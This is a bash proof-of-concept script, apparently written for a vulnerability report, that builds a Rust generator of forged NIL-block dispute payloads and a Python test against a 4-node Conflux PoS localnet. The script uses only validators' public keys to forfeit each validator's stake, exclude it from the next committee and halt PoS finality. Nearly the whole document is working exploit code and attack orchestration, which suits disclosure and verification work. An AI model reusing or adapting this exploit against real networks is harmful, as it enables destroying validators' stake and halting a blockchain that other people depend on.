#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE9.
#
# RACE8 lesson (PHASE 1 froze at round 3 with a window IDENTICAL to the
# RACE6 winner): the sweep recipe was near bit-identical to RACE6's winning
# run and still froze -> RACE6's PHASE-1 success was a marginal case, not a
# robust mechanism. Across RACE6/7/8 the pattern is consistent: every flood
# sweep grinds the tree 1-3 rounds (QCs still form occasionally) and then
# the chain freezes; the sweep itself is the destabilizer — hundreds of
# same-round conflicting proposals + force-votes at stale rounds break the
# round elections / vote aggregation. Window width is not the variable;
# the flooding mechanism is.
#
# RACE9 changes the MECHANISM: surgical injection — ride the pacemaker.
#   1. Detect when the live round ADVANCES, then inject the dispute payload
#      ONCE per newly entered round on every member (~4 proposals per round,
#      vs ~48 per attempt in RACE6-8). No pre-loading of future rounds.
#   2. ONE force-vote volley per round, only at the CURRENT round, for the
#      chosen round-r proposal shared by the most members. Never vote a
#      stale round.
#   3. While the pacemaker holds its round: hands off completely — zero RPC
#      pressure, the honest pipeline keeps working (this is what keeps the
#      chain alive between rounds).
#   4. Fail-fast watchdogs instead of grinding: pacemaker round unchanged
#      >150s, or tree top unchanged >240s while rounds advance -> stop and
#      PRINT node0/pos.log tail (self-diagnosis: the real pacemaker behavior
#      and vote-aggregation failures are in the log, printed automatically).
#   5. Payloads regenerated on epoch change mid-sweep.
#   Kept from RACE8: member-only targeting (never touch a forfeited node),
#   multi-victim payloads in one proposal, chain-health gate before PHASE 2,
#   hardened IMPACT 2 halt-watch (liveness precondition + PoW counter),
#   clean-attribution asserts, scope statement.
#
# Env: POC_PHASE2=0 -> skip halt phase (PHASE 1 + IMPACT 1 only)
# Usage: run from the repository root:  bash poc-RACE9.sh
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE9 (surgical injection: ride the pacemaker, no flood)"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

echo "[4/6] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE9)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC, which also carries the CIP-173 negative
  control. THIS run proves the same payload lands and commits in a real
  4-node network. Delivery uses test_posForcePropose: submission channel only.

ROUND TARGETING (RACE9 — surgical injection)
  RACE6/7/8 proved that a flood sweep (many same-round conflicting proposals
  re-fired every attempt, force-votes at stale rounds) grinds the local chain
  1-3 rounds and then freezes it; RACE8 reproduced RACE6's winning recipe and
  still froze, so RACE6's landing was a marginal case, not a mechanism.
  RACE9 rides the pacemaker instead: inject the payload ONCE per newly
  entered round on every member, ONE vote volley per round at the current
  round only, and hands off while the round holds. Watchdogs stop the sweep
  and print node0/pos.log tail automatically on any freeze.
"""
import os, re, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE9 (surgical injection: ride the pacemaker, no flood)"
PHASE2 = os.environ.get("POC_PHASE2", "1") == "1"
MAX_ROUNDS = 200      # max newly-entered rounds ridden per sweep
WALL_S = 900          # wall-clock cap per sweep
VOTE_WAIT_S = 2.5     # how long to wait for a round-r chosen proposal
FROZEN_S = 150        # pacemaker round unchanged -> fail-fast + pos.log tail
NO_GROWTH_S = 240     # tree top unchanged while rounds advance -> fail-fast


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    poslog = os.path.join(network.options.tmpdir, "node0", "pos.log")

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"],
                        "bls_key": v["bls_key"], "vrf_key": v["vrf_key"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n  {tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try: return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})"); return None

    def chosen(n):
        try: return n.test_posGetChosenProposal()
        except Exception: return None

    def committee_member_addrs():
        ca = committee()
        if not ca:
            return set()
        return {n["address"].replace("0x", "").lower() for n in ca["nodes"]}

    def member_nodes():
        addrs = committee_member_addrs()
        ms = [nodes[v["i"]] for v in victims
              if v["addr"].replace("0x", "").lower() in addrs]
        if ms:
            return ms
        print("    (committee unknown -> sweeping all nodes as fallback)")
        return list(nodes)

    def tree_top():
        blocks = client.pos_get_consensus_blocks()
        rs = [int(x["round"], 16) for x in (blocks if isinstance(blocks, list) else [])
              if isinstance(x, dict) and "round" in x]
        return max(rs) if rs else None

    def tail_poslog(n=40):
        """Self-diagnosis: the REAL pacemaker behavior and vote-aggregation
        failures are in node0/pos.log — printed automatically on failure."""
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - 20000))
                lines = f.read().decode("utf-8", "ignore").splitlines()[-n:]
            print("  ---- node0/pos.log tail ----", flush=True)
            for ln in lines:
                print("  | " + ln[-160:], flush=True)
            print("  ----------------------------", flush=True)
        except Exception as e:
            print(f"  (pos.log unavailable: {e})", flush=True)

    def log_round_hint():
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - 300_000))
                tail = f.read().decode("utf-8", "ignore")
            hits = re.findall(r'"round"\s*:\s*(\d+)', tail) + \
                   re.findall(r'\bround:\s*(\d+)', tail)
            return int(hits[-1]) if hits else None
        except Exception:
            return None

    def live_round():
        """Best live-round estimate: max of the pos.log hint and the member
        chosen-proposal rounds (two independent sources)."""
        rs = []
        l = log_round_hint()
        if l is not None:
            rs.append(l)
        for n in member_nodes():
            c = chosen(n)
            if isinstance(c, dict) and "round" in c:
                rs.append(int(c["round"], 16))
        return max(rs) if rs else None

    def wait_chain_progress(timeout=90):
        """Wait until the block tree advances again — IMPACT 1's epoch
        transition can leave the tail settling before PHASE 2."""
        top = tree_top()
        t0 = time.time()
        while time.time() - t0 < timeout:
            client.generate_empty_blocks(5); time.sleep(2)
            t2 = tree_top()
            if t2 is not None and top is not None and t2 > top:
                return True
            if t2 is not None:
                top = t2
        return False

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee(); power_before = int(cb["totalVotingPower"], 0)
    print(f"\n  committee members={len(cb['nodes'])} total_power={power_before}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    def sweep(plist, label, max_rounds=MAX_ROUNDS, wall_s=WALL_S):
        """Surgical injection — RIDE the pacemaker, never flood it.

        Per NEWLY ENTERED live round: one volley of dispute-bearing proposals
        from every member, then ONE force-vote volley for the round's chosen
        proposal (the hash shared by the most members). While the round does
        not advance: hands off completely (no proposals, no votes)."""
        ok = err = 0
        samples = []
        multi = {"on": True}

        def shoot(n, r, parent):
            nonlocal ok, err
            if multi["on"]:
                try:
                    n.test_posForcePropose(hex(r), parent,
                                           [p["payload"] for p in plist])
                    ok += 1
                    return
                except Exception as e:
                    multi["on"] = False
                    print(f"    (multi-payload rejected -> per-payload mode: "
                          f"{type(e).__name__}: {e})", flush=True)
            for p in plist:
                try:
                    n.test_posForcePropose(hex(r), parent, [p["payload"]])
                    ok += 1
                except Exception as e:
                    err += 1
                    if len(samples) < 5:
                        samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

        cur_epoch = int(client.pos_status()["epoch"], 0)
        for p in plist:
            g = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)
            p["payload"] = g["payload"]

        h0 = tree_top() or 0
        last_round = h0
        rounds = 0
        printed_head = False
        t_start = time.time()
        t_round_move = time.time()
        last_tree = h0
        t_growth = time.time()

        while rounds < max_rounds and time.time() - t_start < wall_s:
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, ok, err, samples, rounds

            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            mems = member_nodes()
            for n in mems:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    by_round.setdefault(int(c["round"], 16), c["hash"])
            if not by_round:
                print(f"  FATAL: no parent blocks; raw={blocks}")
                pytest.fail("cannot derive any parent block")

            h = max(by_round)
            lr = live_round()
            current = max(h, lr or 0)

            e_now = int(client.pos_status()["epoch"], 0)
            if e_now != cur_epoch:
                cur_epoch = e_now
                for p in plist:
                    g = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)
                    p["payload"] = g["payload"]
                print(f"    epoch now {cur_epoch} -> payloads regenerated", flush=True)

            if current <= last_round:
                # pacemaker holds its round: hands off completely
                client.generate_empty_blocks(1)
                if time.time() - t_round_move > FROZEN_S:
                    print(f"  FAIL-FAST: pacemaker frozen at round {current} "
                          f"(tree_top={h}) for >{FROZEN_S}s", flush=True)
                    tail_poslog()
                    return False, ok, err, samples, rounds
                time.sleep(0.4)
                continue

            parent = by_round[h]
            for r in range(last_round + 1, current + 1):
                if r <= 0:
                    continue
                rounds += 1
                if not printed_head:
                    print(f"  {label}: members={[n.index for n in mems]} "
                          f"tree_top={h} live_round={lr} parent={parent[:16]}..",
                          flush=True)
                    printed_head = True
                for n in mems:
                    shoot(n, r, parent)
            last_round = current
            t_round_move = time.time()

            # ONE vote volley, only at the current round, for the chosen
            # proposal shared by the most members (never a stale round)
            vote_hash = None
            t0 = time.time()
            while time.time() - t0 < VOTE_WAIT_S and vote_hash is None:
                counts = {}
                for n in mems:
                    c = chosen(n)
                    if isinstance(c, dict) and "hash" in c and "round" in c \
                            and int(c["round"], 16) == current:
                        counts[c["hash"]] = counts.get(c["hash"], 0) + 1
                if counts:
                    vote_hash = max(counts, key=lambda k: counts[k])
                else:
                    time.sleep(0.25)
            voted = False
            if vote_hash and (live_round() or current) <= current:
                for n in mems:
                    try:
                        n.test_posForceVoteProposal(vote_hash)
                        voted = True
                    except Exception:
                        pass

            t2 = tree_top()
            if t2 is not None and t2 > last_tree:
                last_tree = t2
                t_growth = time.time()
            if rounds % 5 == 0 or rounds <= 3:
                print(f"    round {current} (#{rounds}) ok={ok} err={err} "
                      f"tree_top={t2} voted={'y' if voted else 'n'} "
                      f"available={[avail(p['addr']) for p in plist]}", flush=True)
            if time.time() - t_growth > NO_GROWTH_S:
                print(f"  FAIL-FAST: tree top stuck at {last_tree} for >{NO_GROWTH_S}s "
                      f"while rounds kept advancing (now {current}) — our proposals "
                      f"never win a QC; pos.log tail below", flush=True)
                tail_poslog()
                return False, ok, err, samples, rounds

            client.generate_empty_blocks(2)
            time.sleep(0.2)
        print(f"  sweep exhausted: rounds={rounds} ok={ok} err={err}", flush=True)
        tail_poslog()
        return False, ok, err, samples, rounds

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, ok, err, samples, rr = sweep([v0], "node0")
    print(f"\n  force_propose OK={ok} ERR={err}  rounds ridden={rr}")
    for s in samples: print(f"  ERR: {s}")
    print("  NOTE: retries may differ by timestamp — a proposer-side artifact of")
    print("        the debug hook. The victim signs nothing; evidence is fabricated.")
    assert landed, "dispute never committed — see pos.log tail printed above"
    print(f"  dispute COMMITTED after riding {rr} rounds", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\n  NOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("        maturity. The forfeit shows as availableVotes=0 plus")
    print("        exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    for v in victims[1:]:
        assert int(after1[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on node{v['i']} — attribution not clean"
    print("\n  attribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]: print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\n  victim present in committee: {present}")
    print("  (total_power is context only; committee size varies between terms")
    print("   for unrelated reasons, so it is NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\n  IMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)

    if not PHASE2:
        banner("RESULT"); print("  Phase 1 complete. POC_PHASE2=1 adds halt.\n", flush=True); return

    banner("PHASE 2 — dispute the REMAINING validators in ONE sweep, then observe HALT")
    print("  health gate: the block tree must be advancing again after IMPACT 1's", flush=True)
    healthy = wait_chain_progress()
    print(f"  chain advancing again: {healthy}", flush=True)
    if not healthy:
        tail_poslog()
    assert healthy, ("chain did not advance before PHASE 2 — a sweep on a frozen "
                     "chain is meaningless; pos.log tail printed above")
    rest = victims[1:]
    l2, ok2, err2, s2, rr2 = sweep(rest, "node1-3")
    print(f"\n  force_propose OK={ok2} ERR={err2}  rounds ridden={rr2}", flush=True)
    for s in s2: print(f"    ERR: {s}")
    assert l2, "disputes against the remaining validators never committed"
    print("  disputes against node1-3 COMMITTED", flush=True)
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — terminal state: empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  all validators forfeited mid-epoch {epA}. The epoch's verifier is")
    print("  cached, so the chain must still commit until the term boundary.")
    print("  LIVENESS PRECONDITION: the epoch must actually advance past the")
    print("  forfeits. If it does not, the run is a harness artifact and no halt")
    print("  claim is made (a frozen epoch alone proves nothing).", flush=True)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, ("epoch never advanced after the forfeits — chain was already "
                   "stalled by the harness; halt-watch would be meaningless")
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    if ca2:
        print(f"  committee at epoch {epB}: members={len(ca2['nodes'])} "
              f"total_power={int(ca2['totalVotingPower'],0)}")
        for nd in ca2["nodes"]: print(f"    {json.dumps(nd)}")
    empty = ca2 is not None and (len(ca2["nodes"]) == 0
                                 or int(ca2["totalVotingPower"], 0) == 0)
    print(f"  empty/zero-power committee at the boundary: {empty}")
    print(f"  halt watch: PoW keeps mining; PoS epoch must freeze at {epB} for 45s...", flush=True)
    mined = 0
    t_end = time.time() + 45
    while time.time() < t_end:
        client.generate_empty_blocks(5)
        mined += 5
        time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    print(f"  PoW mined {mined} empty blocks during the watch; "
          f"PoS epoch after watch = {epC}", flush=True)
    halted = (epC == epB)
    print(f"  halted = {halted}", flush=True)
    assert halted, (f"PoS advanced past the boundary ({epB} -> {epC}) despite "
                    "the forfeited committee — committee contents printed above")
    if empty:
        print("  CONFIRMED: boundary elected an empty/zero-power committee ->")
        print("  no QC possible -> PoS finality halted while PoW keeps producing.")
    else:
        print("  halt observed; committee query unavailable/unclear at the boundary.")
    print("\n  Boundary note: PoS unlock signal suppressed (in-process PoC STEP 4).")
    print("  PoW-contract fund effects are out of scope here.\n", flush=True)

    banner("RESULT")
    print("  Phase 1: one validator forfeited; only it changed; excluded next term.")
    print("  Phase 2: remaining validators forfeited in one sweep; terminal state above.")
    print("  All four: availableVotes 2000 -> 0 via forged NIL-block disputes.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running (PHASE2=${POC_PHASE2:-1})..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
exit "$RC"
